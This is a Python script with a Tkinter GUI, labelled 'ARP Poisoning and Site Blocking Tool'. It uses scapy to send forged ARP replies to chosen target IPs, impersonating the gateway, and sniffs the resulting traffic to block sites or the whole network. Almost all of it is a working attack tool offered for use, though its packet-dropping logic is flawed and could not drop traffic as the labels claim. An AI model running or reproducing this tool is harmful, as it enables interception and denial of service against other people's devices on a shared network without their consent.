import tkinter as tk
from tkinter import messagebox
from scapy.all import ARP, Ether, srp, send, sniff, get_if_raw_hwaddr
from scapy.layers.inet import IP
import threading
import time
import socket
import sys

# Global Variables
targets = []
gateway_ip = None
spoof_ip = None
interface = None
block_sites = []
block_mode = False
blocked_ips = []
block_all = False
stop_event = threading.Event()  # Event to signal threads to stop
sniff_thread = None
arp_thread = None

def poison_arp(target_ip, target_mac, gateway_ip, gateway_mac):
    """Send ARP poison packets to the target"""
    arp_response = ARP(op=2, psrc=gateway_ip, pdst=target_ip, hwdst=target_mac, hwsrc=spoof_ip)
    send(arp_response, verbose=False)

def restore_arp(target_ip, target_mac, gateway_ip, gateway_mac):
    """Restore ARP tables to their original state"""
    arp_response = ARP(op=2, psrc=gateway_ip, pdst=target_ip, hwdst=target_mac, hwsrc=gateway_mac)
    send(arp_response, count=4, verbose=False)

def get_mac(ip):
    """Get MAC address for a given IP"""
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast/arp_request
    answered_list = srp(arp_request_broadcast, timeout=1, verbose=False)[0]
    if answered_list:
        return answered_list[0][1].hwsrc
    else:
        return None

def arp_poison(target_ips, gateway_ip, interface):
    """Perform ARP poisoning on target IPs"""
    global spoof_ip
    spoof_ip = get_if_raw_hwaddr(interface)[1]
    gateway_mac = get_mac(gateway_ip)

    if not gateway_mac:
        print(f"Could not get MAC address for gateway {gateway_ip}")
        return

    while not stop_event.is_set():
        for target_ip in target_ips:
            target_mac = get_mac(target_ip)
            if target_mac:
                poison_arp(target_ip, target_mac, gateway_ip, gateway_mac)
        time.sleep(2)  # Delay between poisoning packets

    # Cleanup
    print("Restoring ARP tables...")
    for target_ip in target_ips:
        target_mac = get_mac(target_ip)
        if target_mac:
            restore_arp(target_ip, target_mac, gateway_ip, gateway_mac)

def packet_callback(packet):
    """Callback function to filter packets"""
    if packet.haslayer(IP):
        ip_dst = packet[IP].dst

        # Block the traffic if block mode is active
        if block_mode:
            if block_all or ip_dst in blocked_ips:
                print(f"Blocking traffic to {ip_dst}")
                return  # Drop the packet
        elif block_sites:
            # Check if the traffic is to any of the specified sites
            for site in block_sites:
                try:
                    if ip_dst == socket.gethostbyname(site):
                        print(f"Blocking traffic to {ip_dst}")
                        return  # Drop the packet
                except Exception:
                    continue

def start_packet_sniffing():
    """Start packet sniffing for blocking specified sites"""
    global blocked_ips
    blocked_ips = []

    if block_all:
        # Get the network range from the gateway IP and subnet mask
        network = get_network_range(gateway_ip)
        blocked_ips.extend(network)
    elif block_mode and block_sites:
        for site in block_sites:
            try:
                blocked_ips.append(socket.gethostbyname(site))
            except Exception as e:
                print(f"Error resolving domain {site}: {e}")

    sniff(prn=packet_callback, store=0, iface=interface)

def get_network_range(gateway_ip):
    """Calculate network range for blocking all IPs"""
    network_range = []
    subnet = get_subnet_mask(gateway_ip)
    network_ip = '.'.join(gateway_ip.split('.')[:3]) + '.'
    for i in range(1, 255):
        network_range.append(f"{network_ip}{i}")
    return network_range

def get_subnet_mask(ip):
    """Get subnet mask for the IP"""
    # This function should be adapted based on the actual subnet mask
    # For simplicity, assume a common subnet mask
    return "255.255.255.0"

def start_arp_poisoning():
    """Start ARP poisoning and site blocking"""
    global targets, gateway_ip, interface, block_sites, block_mode, block_all

    targets = entry_targets.get().split(',')
    gateway_ip = entry_gateway.get()
    interface = entry_interface.get()
    block_sites = entry_block_sites.get().split(',')
    block_mode = bool(block_sites) or entry_block_all.get().strip().lower() == 'yes'
    block_all = entry_block_all.get().strip().lower() == 'yes'

    if block_all:
        print(f"Blocking all traffic on the network.")
    elif block_mode:
        print(f"Blocking traffic to: {', '.join(block_sites)}")

    global sniff_thread, arp_thread
    stop_event.clear()  # Clear the stop event to allow threads to start

    # Start the packet sniffing in a separate thread
    sniff_thread = threading.Thread(target=start_packet_sniffing)
    sniff_thread.start()

    # Start the ARP poisoning in a separate thread
    arp_thread = threading.Thread(target=arp_poison, args=(targets, gateway_ip, interface))
    arp_thread.start()

def stop_arp_poisoning():
    """Stop ARP poisoning and restore ARP tables"""
    print("Stopping ARP poisoning...")
    stop_event.set()  # Signal threads to stop

    if sniff_thread and sniff_thread.is_alive():
        sniff_thread.join(timeout=5)  # Wait for sniffing thread to stop
    if arp_thread and arp_thread.is_alive():
        arp_thread.join(timeout=5)  # Wait for ARP thread to stop

    # Cleanup and exit
    print("ARP poisoning stopped and cleanup complete.")
    root.destroy()

def on_closing():
    """Handle window close event"""
    stop_arp_poisoning()

# Create the GUI application
root = tk.Tk()
root.title("ARP Poisoning and Site Blocking Tool")

# Create and place widgets
tk.Label(root, text="Target IPs (comma-separated):").pack(pady=5)
entry_targets = tk.Entry(root, width=50)
entry_targets.pack(pady=5)

tk.Label(root, text="Gateway IP:").pack(pady=5)
entry_gateway = tk.Entry(root, width=50)
entry_gateway.pack(pady=5)

tk.Label(root, text="Network Interface:").pack(pady=5)
entry_interface = tk.Entry(root, width=50)
entry_interface.pack(pady=5)

tk.Label(root, text="Sites to Block (comma-separated):").pack(pady=5)
entry_block_sites = tk.Entry(root, width=50)
entry_block_sites.pack(pady=5)

tk.Label(root, text="Block All Network (yes/no):").pack(pady=5)
entry_block_all = tk.Entry(root, width=50)
entry_block_all.pack(pady=5)

tk.Button(root, text="Start ARP Poisoning", command=start_arp_poisoning).pack(pady=10)
tk.Button(root, text="Stop ARP Poisoning", command=stop_arp_poisoning).pack(pady=10)

# Add creator label
creator_label = tk.Label(root, text="Created by Jafarali-SHO", font=("Arial", 10, "italic"))
creator_label.pack(pady=10)

# Handle window close event
root.protocol("WM_DELETE_WINDOW", on_closing)

# Run the GUI main loop
root.mainloop()
